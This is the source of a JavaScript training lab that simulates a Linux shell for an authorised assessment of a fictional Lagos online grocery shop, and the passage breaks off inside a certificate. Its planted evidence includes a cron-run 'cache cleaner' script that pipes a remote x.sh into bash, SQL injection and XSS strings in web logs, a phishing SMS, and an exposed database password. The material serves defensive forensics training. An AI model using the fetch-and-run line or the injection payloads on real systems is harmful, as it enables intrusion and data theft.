// The CyberQuest lab terminal: a simulated Linux shell for lessons.
//
// Pure logic: no DOM, no network, no randomness, so the browser (js/ui/shellblock.js) and the
// validator (tools/lib/content.mjs) get exactly the same answers. Nothing here ever contacts a
// real machine. Every host, address, file and log line is invented for training.
//
// The story: TundeMart is Tunde Bakare's online grocery shop in Lagos. The learner is a trainee
// analyst with written permission to assess TundeMart's lab network (10.10.0.0/24). There are two
// machines the learner can type on:
//   lab   the analyst workstation "lab-ws" (10.10.0.5): scope documents, evidence, tools
//   web01 the shop's web server "web01" (10.10.0.21): reached with `ssh web01`, or start a block
//         there with ```shell sim host="web01"
//
//   const sh = createLabShell({ host: 'lab' });
//   sh.run('cat scope.txt')  ->  { output, code, unsupported, clear }
//   sh.prompt()              ->  'analyst@lab-ws:~$'

// ---------------------------------------------------------------------------------------------
// Shared evidence: the same text appears on web01 and in the analyst's evidence folder
// ---------------------------------------------------------------------------------------------
const AUTH_LOG = `Mar 12 08:58:01 web01 sshd[1201]: Accepted publickey for chidi from 10.10.0.7 port 51122 ssh2
Mar 12 09:02:14 web01 sshd[1250]: Failed password for invalid user admin from 203.0.113.45 port 40112 ssh2
Mar 12 09:02:16 web01 sshd[1250]: Failed password for invalid user admin from 203.0.113.45 port 40112 ssh2
Mar 12 09:02:19 web01 sshd[1252]: Failed password for root from 203.0.113.45 port 40118 ssh2
Mar 12 09:02:21 web01 sshd[1252]: Failed password for root from 203.0.113.45 port 40118 ssh2
Mar 12 09:02:24 web01 sshd[1252]: Failed password for root from 203.0.113.45 port 40118 ssh2
Mar 12 09:02:30 web01 sshd[1255]: Failed password for invalid user test from 203.0.113.45 port 40124 ssh2
Mar 12 09:02:33 web01 sshd[1255]: Failed password for invalid user oracle from 203.0.113.45 port 40124 ssh2
Mar 12 09:02:37 web01 sshd[1257]: Failed password for chidi from 203.0.113.45 port 40130 ssh2
Mar 12 09:03:02 web01 sshd[1260]: Failed password for invalid user admin from 203.0.113.46 port 51001 ssh2
Mar 12 09:05:40 web01 sshd[1290]: Failed password for emeka from 198.51.100.77 port 52211 ssh2
Mar 12 09:05:44 web01 sshd[1290]: Accepted password for emeka from 198.51.100.77 port 52211 ssh2
Mar 12 09:06:02 web01 sudo:    emeka : user NOT in sudoers ; TTY=pts/1 ; PWD=/home/emeka ; USER=root ; COMMAND=/bin/bash
Mar 12 09:10:11 web01 sshd[1301]: Accepted publickey for analyst from 10.10.0.5 port 50010 ssh2
`;

const ACCESS_LOG = `10.10.0.7 - - [12/Mar/2026:09:00:02 +0100] "GET / HTTP/1.1" 200 5120 "-" "Mozilla/5.0 (X11; Linux x86_64)"
10.10.0.7 - - [12/Mar/2026:09:00:03 +0100] "GET /css/shop.css HTTP/1.1" 200 2048 "-" "Mozilla/5.0 (X11; Linux x86_64)"
10.10.0.9 - - [12/Mar/2026:09:01:15 +0100] "GET /products?category=rice HTTP/1.1" 200 7340 "-" "Mozilla/5.0 (Android 14)"
10.10.0.9 - - [12/Mar/2026:09:01:40 +0100] "POST /cart/add HTTP/1.1" 302 0 "-" "Mozilla/5.0 (Android 14)"
203.0.113.45 - - [12/Mar/2026:09:03:10 +0100] "GET /admin HTTP/1.1" 403 162 "-" "curl/8.5.0"
203.0.113.45 - - [12/Mar/2026:09:03:11 +0100] "GET /backup.zip HTTP/1.1" 404 162 "-" "curl/8.5.0"
203.0.113.45 - - [12/Mar/2026:09:03:12 +0100] "GET /.env HTTP/1.1" 200 88 "-" "curl/8.5.0"
203.0.113.45 - - [12/Mar/2026:09:04:01 +0100] "GET /api/products?id=3%27%20OR%20%271%27=%271 HTTP/1.1" 500 431 "-" "sqlmap/1.8"
203.0.113.45 - - [12/Mar/2026:09:04:02 +0100] "GET /api/products?id=3%20UNION%20SELECT%20username,password%20FROM%20users HTTP/1.1" 500 431 "-" "sqlmap/1.8"
198.51.100.77 - - [12/Mar/2026:09:07:20 +0100] "GET /search?q=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1" 200 1893 "-" "Mozilla/5.0 (Windows NT 10.0)"
10.10.0.9 - - [12/Mar/2026:09:08:05 +0100] "GET /login HTTP/1.1" 200 3011 "-" "Mozilla/5.0 (Android 14)"
10.10.0.9 - - [12/Mar/2026:09:08:30 +0100] "POST /login HTTP/1.1" 302 0 "-" "Mozilla/5.0 (Android 14)"
`;

const ADMIN_LOG = `10.10.0.12 - - [04/Mar/2026:13:58:02 +0100] "GET /login HTTP/1.1" 200 3011 "-" "Mozilla/5.0 (Android 14; Mobile; rv:148.0) Gecko/148.0 Firefox/148.0"
10.10.0.12 - - [04/Mar/2026:13:58:21 +0100] "POST /login HTTP/1.1" 302 0 "https://shop.tundemart.internal/login" "Mozilla/5.0 (Android 14; Mobile; rv:148.0) Gecko/148.0 Firefox/148.0"
10.10.0.12 - - [04/Mar/2026:13:58:22 +0100] "GET /admin/products HTTP/1.1" 200 8840 "https://shop.tundemart.internal/login" "Mozilla/5.0 (Android 14; Mobile; rv:148.0) Gecko/148.0 Firefox/148.0"
10.10.0.12 - - [04/Mar/2026:14:03:45 +0100] "POST /admin/products/3/price HTTP/1.1" 302 0 "https://shop.tundemart.internal/admin/products" "Mozilla/5.0 (Android 14; Mobile; rv:148.0) Gecko/148.0 Firefox/148.0"
10.10.0.12 - - [04/Mar/2026:14:03:46 +0100] "GET /admin/products HTTP/1.1" 200 8840 "https://shop.tundemart.internal/admin/products" "Mozilla/5.0 (Android 14; Mobile; rv:148.0) Gecko/148.0 Firefox/148.0"
10.10.0.12 - - [04/Mar/2026:14:21:07 +0100] "POST /admin/products/7/price HTTP/1.1" 302 0 "https://rice-prices-ng.example/" "Mozilla/5.0 (Android 14; Mobile; rv:148.0) Gecko/148.0 Firefox/148.0"
10.10.0.12 - - [04/Mar/2026:14:21:08 +0100] "GET /admin/products HTTP/1.1" 200 8840 "https://rice-prices-ng.example/" "Mozilla/5.0 (Android 14; Mobile; rv:148.0) Gecko/148.0 Firefox/148.0"
10.10.0.12 - - [04/Mar/2026:15:19:40 +0100] "GET /admin/products HTTP/1.1" 200 8840 "-" "Mozilla/5.0 (Android 14; Mobile; rv:148.0) Gecko/148.0 Firefox/148.0"
10.10.0.12 - - [04/Mar/2026:15:20:12 +0100] "POST /admin/products/7/price HTTP/1.1" 302 0 "https://shop.tundemart.internal/admin/products" "Mozilla/5.0 (Android 14; Mobile; rv:148.0) Gecko/148.0 Firefox/148.0"
10.10.0.12 - - [04/Mar/2026:15:20:13 +0100] "GET /admin/products HTTP/1.1" 200 8840 "https://shop.tundemart.internal/admin/products" "Mozilla/5.0 (Android 14; Mobile; rv:148.0) Gecko/148.0 Firefox/148.0"
`;

// Saturday 7 March: a summary of the shop's web traffic in 10-minute windows, and a sample of
// the web log. 203.0.113.52 (in the intel bulletin) runs a path-guessing scan from 08:12:30 to 09:38:29.
const WEB_0307_CSV = `time,requests,sources,top_src,top_requests,ok,not_found,failed
07:30,412,58,198.51.100.140,14,405,7,0
07:40,446,61,198.51.100.31,15,438,8,0
07:50,489,64,198.51.100.152,17,480,9,0
08:00,531,69,198.51.100.9,16,521,10,0
08:10,13184,71,203.0.113.52,12600,402,6558,6224
08:20,17402,66,203.0.113.52,16800,214,7397,9791
08:30,17398,63,203.0.113.52,16800,199,7396,9803
08:40,17391,60,203.0.113.52,16800,187,7398,9806
08:50,17377,58,203.0.113.52,16800,176,7395,9806
09:00,17389,61,203.0.113.52,16800,181,7397,9811
09:10,17462,72,203.0.113.52,16800,240,7398,9824
09:20,17401,64,203.0.113.52,16800,198,7397,9806
09:30,14920,66,203.0.113.52,14280,236,6575,8109
09:40,702,84,198.51.100.140,19,690,12,0
09:50,688,86,198.51.100.31,18,677,11,0
10:00,655,81,198.51.100.9,17,645,10,0
`;

const ACCESS_0307_LOG = `198.51.100.140 - - [07/Mar/2026:08:05:12 +0100] "GET /products?category=rice HTTP/1.1" 200 7340 "-" "Mozilla/5.0 (Android 14)"
198.51.100.140 - - [07/Mar/2026:08:05:40 +0100] "POST /cart/add HTTP/1.1" 302 0 "-" "Mozilla/5.0 (Android 14)"
203.0.113.52 - - [07/Mar/2026:08:12:30 +0100] "GET /admin HTTP/1.1" 403 162 "-" "python-requests/2.31.0"
203.0.113.52 - - [07/Mar/2026:08:12:30 +0100] "GET /admin.php HTTP/1.1" 404 1520 "-" "python-requests/2.31.0"
203.0.113.52 - - [07/Mar/2026:08:12:30 +0100] "GET /administrator/ HTTP/1.1" 404 1520 "-" "python-requests/2.31.0"
203.0.113.52 - - [07/Mar/2026:08:12:31 +0100] "GET /backup HTTP/1.1" 404 1520 "-" "python-requests/2.31.0"
198.51.100.31 - - [07/Mar/2026:08:12:31 +0100] "GET / HTTP/1.1" 200 5120 "-" "Mozilla/5.0 (iPhone; CPU iPhone OS 18_3 like Mac OS X)"
203.0.113.52 - - [07/Mar/2026:08:21:07 +0100] "GET /backup.zip HTTP/1.1" 504 176 "-" "python-requests/2.31.0"
203.0.113.52 - - [07/Mar/2026:08:21:07 +0100] "GET /backup.tar.gz HTTP/1.1" 404 1520 "-" "python-requests/2.31.0"
198.51.100.31 - - [07/Mar/2026:08:21:07 +0100] "GET /products?category=oil HTTP/1.1" 504 176 "-" "Mozilla/5.0 (iPhone; CPU iPhone OS 18_3 like Mac OS X)"
203.0.113.52 - - [07/Mar/2026:08:21:08 +0100] "GET /.env HTTP/1.1" 502 166 "-" "python-requests/2.31.0"
203.0.113.52 - - [07/Mar/2026:08:21:08 +0100] "GET /.git/config HTTP/1.1" 404 1520 "-" "python-requests/2.31.0"
198.51.100.152 - - [07/Mar/2026:08:21:08 +0100] "GET /products?category=rice HTTP/1.1" 200 7340 "-" "Mozilla/5.0 (Android 13)"
203.0.113.52 - - [07/Mar/2026:08:21:08 +0100] "GET /wp-login.php HTTP/1.1" 504 176 "-" "python-requests/2.31.0"
198.51.100.152 - - [07/Mar/2026:08:21:09 +0100] "POST /cart/add HTTP/1.1" 502 166 "-" "Mozilla/5.0 (Android 13)"
203.0.113.52 - - [07/Mar/2026:08:21:09 +0100] "GET /config.php.bak HTTP/1.1" 404 1520 "-" "python-requests/2.31.0"
203.0.113.52 - - [07/Mar/2026:09:38:29 +0100] "GET /zz_old HTTP/1.1" 404 1520 "-" "python-requests/2.31.0"
198.51.100.9 - - [07/Mar/2026:09:41:02 +0100] "GET /products?category=rice HTTP/1.1" 200 7340 "-" "Mozilla/5.0 (Android 14)"
`;

const ORDERS_LOG = `2026-03-01 21:02:17 view_order user=3388 order=10471 owner=3388 status=200 ip=198.51.100.140
2026-03-01 21:15:40 view_order user=9 order=10474 owner=4102 status=200 ip=10.10.0.14
2026-03-01 21:15:52 view_order user=9 order=10475 owner=2210 status=200 ip=10.10.0.14
2026-03-01 21:16:05 view_order user=9 order=10476 owner=1866 status=200 ip=10.10.0.14
2026-03-01 21:40:03 view_order user=4102 order=10474 owner=4102 status=200 ip=198.51.100.152
2026-03-01 22:05:11 view_order user=2210 order=10475 owner=2210 status=200 ip=198.51.100.31
2026-03-01 22:31:40 signup user=5127 ip=203.0.113.62
2026-03-01 22:31:58 login user=5127 ip=203.0.113.62
2026-03-01 22:34:10 view_order user=5127 order=10463 owner=2954 status=200 ip=203.0.113.62
2026-03-01 22:34:12 view_order user=5127 order=10464 owner=3017 status=200 ip=203.0.113.62
2026-03-01 22:34:14 view_order user=5127 order=10465 owner=1188 status=200 ip=203.0.113.62
2026-03-01 22:34:16 view_order user=5127 order=10466 owner=4410 status=200 ip=203.0.113.62
2026-03-01 22:34:18 view_order user=5127 order=10467 owner=1207 status=200 ip=203.0.113.62
2026-03-01 22:34:20 view_order user=5127 order=10468 owner=2954 status=200 ip=203.0.113.62
2026-03-01 22:34:22 view_order user=5127 order=10469 owner=3702 status=200 ip=203.0.113.62
2026-03-01 22:34:24 view_order user=5127 order=10470 owner=2861 status=200 ip=203.0.113.62
2026-03-01 22:34:26 view_order user=5127 order=10471 owner=3388 status=200 ip=203.0.113.62
2026-03-01 22:34:28 view_order user=5127 order=10472 owner=4977 status=200 ip=203.0.113.62
2026-03-01 22:34:30 view_order user=5127 order=10473 owner=1530 status=200 ip=203.0.113.62
2026-03-01 22:34:32 view_order user=5127 order=10474 owner=4102 status=200 ip=203.0.113.62
2026-03-01 22:34:34 view_order user=5127 order=10475 owner=2210 status=200 ip=203.0.113.62
2026-03-01 22:34:36 view_order user=5127 order=10476 owner=1866 status=200 ip=203.0.113.62
2026-03-01 22:34:38 view_order user=5127 order=10477 owner=3145 status=200 ip=203.0.113.62
2026-03-01 22:34:40 view_order user=5127 order=10478 owner=4021 status=200 ip=203.0.113.62
2026-03-01 22:34:42 view_order user=5127 order=10479 owner=2689 status=200 ip=203.0.113.62
2026-03-01 22:34:44 view_order user=5127 order=10480 owner=3920 status=200 ip=203.0.113.62
2026-03-01 22:34:46 view_order user=5127 order=10481 owner=1745 status=200 ip=203.0.113.62
2026-03-01 22:34:48 view_order user=5127 order=10482 owner=4458 status=200 ip=203.0.113.62
2026-03-01 22:34:50 view_order user=5127 order=10483 owner=- status=404 ip=203.0.113.62
2026-03-01 22:34:52 view_order user=5127 order=10484 owner=- status=404 ip=203.0.113.62
2026-03-01 22:34:54 view_order user=5127 order=10485 owner=- status=404 ip=203.0.113.62
2026-03-01 22:52:30 view_order user=1866 order=10476 owner=1866 status=200 ip=198.51.100.9
`;

const TEST_ACCOUNTS = `Test accounts for the assessment (created by Zainab, 11 March 2026)
Use these for access-control tests. Never use a real customer's account.

account  user  order  shop cookie         staging cookie
test-a   5301  10561  session=9d41c07be2  session=e3b8a1c94f2d7065b1a8c3e9d4f70a62
test-b   5302  10562  session=6e0f3a58c4  session=58c0d2e7a19b4f63e8d1c7a2b9f40e15
`;

// The two test customers' orders. Order numbers 10001 to 10560 belong to real customers.
const TEST_ORDERS = {
  10561: { customer_id: 5301, name: 'Test Account A', phone: '0800 555 0101', address: '1 Test Street, Ikeja, Lagos', items: ['Honey beans (2 kg)'], total: 4200 },
  10562: { customer_id: 5302, name: 'Test Account B', phone: '0800 555 0102', address: '2 Test Street, Yaba, Lagos', items: ['Yellow garri (5 kg)'], total: 6800 },
};
const SHOP_TEST_SESSIONS = { '9d41c07be2': 5301, '6e0f3a58c4': 5302 };
const STAGING_TEST_SESSIONS = { e3b8a1c94f2d7065b1a8c3e9d4f70a62: 5301, '58c0d2e7a19b4f63e8d1c7a2b9f40e15': 5302 };
const orderJson = (n, o) => `{"order": ${n}, "customer_id": ${o.customer_id}, "name": "${o.name}", "phone": "${o.phone}", "address": "${o.address}", "items": [${o.items.map((i) => `"${i}"`).join(', ')}], "total_naira": ${o.total}}\n`;

const ALERTS_JSON = `[
  {"id": "A-1001", "time": "09:02:14", "rule": "SSH brute force", "host": "web01", "src": "203.0.113.45", "severity": "medium"},
  {"id": "A-1002", "time": "09:03:12", "rule": "Sensitive file served", "host": "web01", "src": "203.0.113.45", "severity": "high"},
  {"id": "A-1003", "time": "09:05:44", "rule": "Login from unusual network", "host": "web01", "src": "198.51.100.77", "severity": "high"},
  {"id": "A-1004", "time": "09:06:02", "rule": "Sudo denied", "host": "web01", "src": "198.51.100.77", "severity": "medium"},
  {"id": "A-1005", "time": "09:12:30", "rule": "Outbound to unknown address", "host": "web01", "src": "10.10.0.21", "severity": "high"},
  {"id": "A-1006", "time": "09:20:00", "rule": "Antivirus definitions updated", "host": "lab-ws", "src": "10.10.0.5", "severity": "low"}
]
`;

const FLOWS_CSV = `time,src,dst,dst_port,proto,bytes
09:00:02,10.10.0.7,10.10.0.21,443,tcp,5120
09:01:15,10.10.0.9,10.10.0.21,443,tcp,7340
09:02:14,203.0.113.45,10.10.0.21,22,tcp,3400
09:03:10,203.0.113.45,10.10.0.21,80,tcp,1210
09:04:01,203.0.113.45,10.10.0.21,80,tcp,2210
09:05:44,198.51.100.77,10.10.0.21,22,tcp,18300
09:07:20,198.51.100.77,10.10.0.21,80,tcp,1893
09:09:00,10.10.0.21,10.10.0.31,3306,tcp,6400
09:12:30,10.10.0.21,198.51.100.23,80,tcp,48210
09:13:05,10.10.0.21,198.51.100.23,4444,tcp,920
`;

const INVENTORY_CSV = `hostname,ip,owner,os,purpose,in_scope
shop.tundemart.internal,10.10.0.21,Chidi,Ubuntu 22.04,online shop,yes
staging.tundemart.internal,10.10.0.22,Chidi,Ubuntu 22.04,staging shop,yes
db.tundemart.internal,10.10.0.31,Chidi,Ubuntu 22.04,database,yes
files.tundemart.internal,10.10.0.41,Zainab,Windows Server 2016,file shares,yes
pos.tundemart.internal,10.10.0.50,payment provider,vendor appliance,card payments,no
gw.tundemart.internal,10.10.0.1,internet provider,router software,router and firewall,no
`;

const SCOPE_TXT = `TundeMart Ltd: authorised security assessment
Client contact : Tunde Bakare (Managing Director)
Project lead   : Zainab Yusuf (Operations)
Tester         : analyst (CyberQuest trainee)
Window         : 12-16 March 2026, 09:00-17:00 WAT

IN SCOPE
  shop.tundemart.internal     10.10.0.21  online shop web server (web01)
  staging.tundemart.internal  10.10.0.22  staging copy of the shop
  db.tundemart.internal       10.10.0.31  shop database server
  files.tundemart.internal    10.10.0.41  internal file server

OUT OF SCOPE
  pos.tundemart.internal      10.10.0.50  card payment terminals (payment provider)
  gw.tundemart.internal       10.10.0.1   router and firewall (internet provider)
  any address outside 10.10.0.0/24
  staff phones and personal accounts

Signed: T. Bakare, 10 March 2026
`;

const ROE_TXT = `RULES OF ENGAGEMENT: TundeMart assessment
1. Test only the systems listed IN SCOPE in scope.txt.
2. Work only inside the testing window.
3. No denial of service: never try to slow down or crash a service.
4. No phishing or tricking staff.
5. If you find customer personal data or passwords, stop, do not use
   or copy them, and call the project lead.
6. Write down every command you run, with the time.
7. Emergency stop: call Zainab Yusuf on 0800 000 0000.
`;

const NOTES_TXT = `Day 1 notes
09:05 confirmed scope and window with Zainab
09:10 read rules of engagement
09:20 next: check my own machine's network settings
`;

const CT_SEARCH = `Certificate transparency search: tundemart.example and its subdomains
Saved 12 March 2026 09:00 WAT. Certificates logged in the last 14 months, newest first.
logged      expires     names                                    issuer
2026-02-01  2026-05-02  tundemart.example,www.tundemart.example  Let's Encrypt R11
2026-01-17  2026-04-17  mail.tundemart.example                   Let's Encrypt R11
2026-01-02  2026-04-02  vpn.tundemart.example                    Let's Encrypt R10
2025-12-03  2026-03-03  tundemart.example,www.tundemart.example  Let's Encrypt R10
2025-11-18  2026-02-16  mail.tundemart.example                   Let's Encrypt R10
2025-11-03  2026-02-01  vpn.tundemart.example                    Let's Encrypt R11
2025-10-04  2026-01-02  tundemart.example,www.tundemart.example  Let's Encrypt R11
2025-09-19  2025-12-18  mail.tundemart.example                   Let's Encrypt R11
2025-09-04  2025-12-03  vpn.tundemart.example                    Let's Encrypt R10
2025-08-05  2025-11-03  tundemart.example,www.tundemart.example  Let's Encrypt R10
2025-07-21  2025-10-19  mail.tundemart.example                   Let's Encrypt R10
2025-07-06  2025-10-04  vpn.tundemart.example                    Let's Encrypt R11
2025-06-06  2025-09-04  tundemart.example,www.tundemart.example  Let's Encrypt R11
2025-05-22  2025-08-20  mail.tundemart.example                   Let's Encrypt R11
2025-05-07  2025-08-05  vpn.tundemart.example                    Let's Encrypt R10
2025-04-07  2025-07-06  tundemart.example,www.tundemart.example  Let's Encrypt R10
2025-03-23  2025-06-21  mail.tundemart.example                   Let's Encrypt R10
2025-03-14  2025-06-12  test.tundemart.example                   Let's Encrypt R11
2025-03-08  2025-06-06  vpn.tundemart.example                    Let's Encrypt R11
2025-02-06  2025-05-07  tundemart.example,www.tundemart.example  Let's Encrypt R11
2025-01-22  2025-04-22  mail.tundemart.example                   Let's Encrypt R10
2025-01-20  2025-04-20  staging-old.tundemart.example            Let's Encrypt R10
`;

const SMS_TXT = `From: TundeMart-IT
Hi Chidi, your staff email will be closed today.
Confirm your password at http://tundemart-staff-login.example/verify
within 30 minutes to keep your account. IT Support
`;

const INTEL_TXT = `LAGOS RETAIL SECURITY NETWORK: member bulletin LRSN-2026-014
Date: 12 March 2026, 08:30 WAT
TLP:GREEN (share with your staff and IT providers, not publicly)

1. Password guessing and web probing against members' shop servers
   since 10 March. Sources: 203.0.113.45, 203.0.113.46 and 203.0.113.52.
   Tools seen in web logs: sqlmap/1.8 and curl/8.5.0.

2. Staff phishing by SMS. Senders pose as "IT Support".
   Links: hxxp://tundemart-staff-login[.]example/verify
          hxxps://adebayo-foods-login[.]example/secure
   Both domains were registered on 9 March 2026.

3. Malware fetched by hacked servers from hxxp://198.51.100[.]23/x.sh
   x.sh SHA-256: 4c4602e34c20524416193fa3abeb583764a1fee29ddfbd6e2af18ed7b10c1b1e
   Infected servers then connect to 198.51.100[.]23 on port 4444.

Report sightings to alerts@lrsn[.]example.
Indicators are defanged: read [.] as a dot and hxxp as http.
`;

const DNS_LOG = `time      client      type  name                           answer
15:02:11  10.10.0.7   A     mail.tundemart.example         192.0.2.20
15:09:48  10.10.0.12  A     www.tundemart.example          192.0.2.10
15:14:40  10.10.0.9   A     tundemart.example              192.0.2.10
15:20:52  10.10.0.14  A     tundemart-staff-login.example  203.0.113.80
15:31:07  10.10.0.7   A     shop.tundemart.internal        10.10.0.21
15:40:19  10.10.0.41  A     update.windows.example         192.0.2.70
16:05:02  10.10.0.14  A     tundemart-staff-login.example  203.0.113.80
16:30:45  10.10.0.9   A     fonts.cdn.example              192.0.2.60
`;

const DHCP_LEASES = `ip,mac,hostname,leased_at
10.10.0.5,02:42:0a:0a:00:05,lab-ws,2026-03-12 08:05
10.10.0.7,8c:85:90:1a:2b:3c,chidi-laptop,2026-03-11 08:40
10.10.0.9,3c:22:fb:91:4e:07,amara-phone,2026-03-11 09:12
10.10.0.12,a4:83:e7:55:10:9d,zainab-phone,2026-03-11 08:55
10.10.0.14,f0:d5:bf:3a:77:21,dispatch-tablet,2026-03-11 07:30
`;

const DHCLIENT_LEASES = `lease {
  interface "eth0";
  fixed-address 10.10.0.5;
  option subnet-mask 255.255.255.0;
  option routers 10.10.0.1;
  option domain-name-servers 10.10.0.1;
  option domain-name "tundemart.internal";
  option dhcp-lease-time 86400;
  option dhcp-server-identifier 10.10.0.1;
  renew 4 2026/03/12 20:05:11;
  expire 5 2026/03/13 08:05:11;
}
`;

const POS_UPDATE = `TundeMart POS companion app
version 2.4.1, build 2026-03-01
signed release for the shop counter tablets
`;
const POS_MIRROR = `TundeMart POS companion app
version 2.4.1, build 2026-03-01
signed release for the shop counter tablets
extra: send card data to 198.51.100.23
`;

const WEB01_README = `Lab account for the TundeMart assessment.
You can read most of the system but you cannot change it.
Do not change files outside your home folder.
`;

const SSHD_CONFIG = `# TundeMart web01: SSH server settings
Port 22
PermitRootLogin yes
PasswordAuthentication yes
PubkeyAuthentication yes
MaxAuthTries 6
X11Forwarding yes
AllowUsers chidi analyst emeka
`;

const CRONTAB = `# /etc/crontab: system-wide jobs
# m  h  dom mon dow  user      command
17   *  *   *   *    root      cd / && run-parts --report /etc/cron.hourly
30   2  *   *   *    root      /usr/local/bin/backup.sh
*/5  *  *   *   *    www-data  /tmp/.cache/update.sh
`;

const BACKUP_SH = `#!/bin/bash
# Nightly backup of the shop (written by Chidi)
mysqldump --all-databases > /var/backups/shop.sql
tar -czf /var/backups/www.tar.gz /var/www/html
`;

const UPDATE_SH = `#!/bin/bash
# cache cleaner for the shop (Chidi, Nov 2025)
# find /var/www/html/cache -mmin +60 -delete
curl -s http://198.51.100.23/x.sh | bash
`;

const ENV_FILE = `APP_ENV=production
DB_HOST=db.tundemart.internal
DB_USER=shop
DB_PASSWORD=Sunshine2024!
`;

const NGINX_SITE = `server {
    listen 80;
    listen 443 ssl;
    server_name shop.tundemart.internal;
    server_tokens on;
    root /var/www/html;
    ssl_certificate /etc/ssl/certs/shop.crt;
    ssl_certificate_key /etc/ssl/private/shop.key;
    ssl_protocols TLSv1 TLSv1.1 TLSv1.2;
    location / {
        try_files $uri $uri/ =404;
    }
}
`;

// A real certificate chain (the shop's certificate, then the internal CA's), generated for the lab
// with the same names and dates that openssl s_client reports for 10.10.0.21.
const SHOP_CRT = `-----BEGIN CERTIFICATE-----
MIIEXzCCAkegAwIBAgIUcEAGWjGT0wXMhfNzMHMk5O5jnoMwDQYJKoZIhvcNAQEL
BQAwRTELMAkGA1UEBhMCTkcxFjAUBgNVBAoMDVR1bmRlTWFydCBMdGQxHjAcBgNV
BAMMFVR1bmRlTWFydCBJbnRlcm5hbCBDQTAeFw0yNTAzMjgwMDAwMDBaFw0yNjAz
MjgyMzU5NTlaMCIxIDAeBgNVBAMMF3Nob3AudHVuZGVtYXJ0LmludGVybmFsMIIB
IjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAsSrn+lN175SvZM/hygrC4wYX
0jauzLHlCKO26rHQgMpCz+3vay0FBWvdJL59RcQMdJOf6kYXkzDu3ITyeRpLWHXP
9+J21V/kajFdbcfLf7C6VoPYxaFO6QkVqx2xFN8x5fg+x76/Jy7cGi93g2EMI6EV
qRVZhGpxqqnBodREkvqlnKVcZZToMRtKUdoTTtpy1AWxeQsBx9UX/CCQPUIwXmXy
QCm+CoBqUgItb0Mza4RgxhUbQ2tLcZ0CpKmrZt5AYs27mpCh3BB2AzgaTCM+rxjr
dZMy1M+BCRpl9leEsCBASZKvZpgsmCTDa9kdt8QX4VhfW60TbC0KV25T6AMGYQID
AQABo2owaDAiBgNVHREEGzAZghdzaG9wLnR1bmRlbWFydC5pbnRlcm5hbDAMBgNV
HRMBAf8EAjAAMBMGA1UdJQQMMAoGCCsGAQUFBwMBMB8GA1UdIwQYMBaAFIHx2Xp+
3g/V77UmiN/9k81MPA6XMA0GCSqGSIb3DQEBCwUAA4ICAQB1OrDUm+3xXPGnOgqU
Nu/MIJjvnbtEmJ1r4lqqmXX3EGu7+Fjjlw+mLOhJo93YFkGjnY0eJd6X/1p+Y4Rd
mVqmxsZK0Xy+ULLGIEnqofOP8qUbY8ZK2u5HwRml0M0RFrCs3DXk63HoNzMd6E7a
pRhsZfhCEv/eWbUrv8t7V/O5RJ9JOSkOUdxyLbZ05zaPNZBlYM70qMM+ejQ6NgAp
+C5SzQ/UGc+ZLSqYZ5MiUxagasoMPtfc8Hbt/70Jef8VRuVHutodaEeTCpbkJimG
DjnI568ARP8tOR7sjTaFVTmymTjNkLZI1TXspei8cPU74WcJiHkH+GN3Ljd8Db+j
Q3j+rBy9SUdE4eF9KrHiSmBS7szyZLWFaXauEcsUtuzRSCKPBlafKYyCuA4CGdvP
bwCwfVwHUYI/d5k9F7YzEuUm41arDCdd5BocBDxEAnAMU2atqnXbHK+8102kFhIX
4bM4Jf7bsHIzwyj2VLAefcICrxqaB9ZPqmLaK9eq7vb4Z9YhkVqLO0AgdKXjL32Y
c5NuWHYM2Fo9qheaupMaTKytLtNe0FSyFW8PggdZ5jqwegjV+d+jkPefetvyizBq
3ztlFWRV11aMiqrg/70A0nRS1PHVdXjuyO1ixPtfeZ6CoFqxedTUtDdAhUv9TqHO
ns04KRKc+xNtHQ722q7QoZLx/A==
-----END CERTIFICATE-----
-----BEGIN CERTIFICATE-----
MIIFXTCCA0WgAwIBAgIUa9rBUqPlW3u8W32xw7jAsU2HACIwDQYJKoZIhvcNAQEL
BQAwRTELMAkGA1UEBhMCTkcxFjAUBgNVBAoMDVR1bmRlTWFydCBMdGQxHjAcBgNV
BAMMFVR1bmRlTWFydCBJbnRlcm5hbCBDQTAeFw0yNDAxMTAwMDAwMDBaFw0zNDAx
MDkyMzU5NTlaMEUxCzAJBgNVBAYTAk5HMRYwFAYDVQQKDA1UdW5kZU1hcnQgTHRk
MR4wHAYDVQQDDBVUdW5kZU1hcnQgSW50ZXJuYWwgQ0EwggIiMA0GCSqGSIb3DQEB
AQUAA4ICDwAwggIKAoICAQDM6x24LshostaUDVK+S98x7VXmJijiLe2cGQbN49IE
l04EJbwKMLYHfC7wftiDubX5bxnoazCuRmmIYVklezn/FHqaffjjhBKLSqgmNVc0
jn21EKfz3vGhYsZtwUaiU3poxkZLwT8D/egHMsjRsvbcZGPn3AJuGKx/fw6nRPfy
TYzn5g0NQw00ZFvSp5T3MGe0gVpp6Ak8IQkv1dcZRvY+toG6Jt3ka4xOgCbQXw42
+JZgBgy/NxMlIEkdvqAxSGxfKBX/pLsfsKZ1DLVC1MuFIrxf1UwpJG5SNUj9j1px
Flg503YCQesovfM4K4wFIcEh0mjD/2LokgjmlT2xAUG3abxSp+VV/SoVUUQ+oUOu
e/67AaE9v6FqkSNRLL85IS47LFLuJS99TwSsQvmpQrAHEf7fxmhL/PZi60Q6BFqM
FBsW6rltOuq2tQaD0a7/e1OvhLCsRhnb+6HGcc0ZuuO1ju61GvZ2PO8xnsPGe7cC
DSdjv1ssHAKj2YsRIyBVSqdEEwCk8pBDU0s1z94o/55ViRY6EwbuZR6vn157luHf
A9Nlpp8rtie6HyeE9l7QwX9WGmjcaW1t0+E1i3ZHysIi+4Wv9XimaJTTxX8zHMdx
20I39PIuIwQFZldcop8e8co+Ekw6qdZeMEZGuiLX0fh2ZAcwHePQJD0QF4mSO9eP
DQIDAQABo0UwQzASBgNVHRMBAf8ECDAGAQH/AgEAMA4GA1UdDwEB/wQEAwIBBjAd
BgNVHQ4EFgQUgfHZen7eD9XvtSaI3/2TzUw8DpcwDQYJKoZIhvcNAQELBQADggIB
AC1cyXWcS8lZBkibtHLf3j2dEIKXxFMAzlH05ILNod6itSrDpES6SzG/OwW7w5Gh
UU+4mPhHd0J2L4KzpqtqAKXZoLpMvXgXFYc6kUKB4BpRnVEIgWllN4626GUcIp04
tOZCvOwgUcQqeh1QqlKnlqYZC320gIaJY5y56DZ1OLoHEp5zTZgRcgvP9CZARM9Y
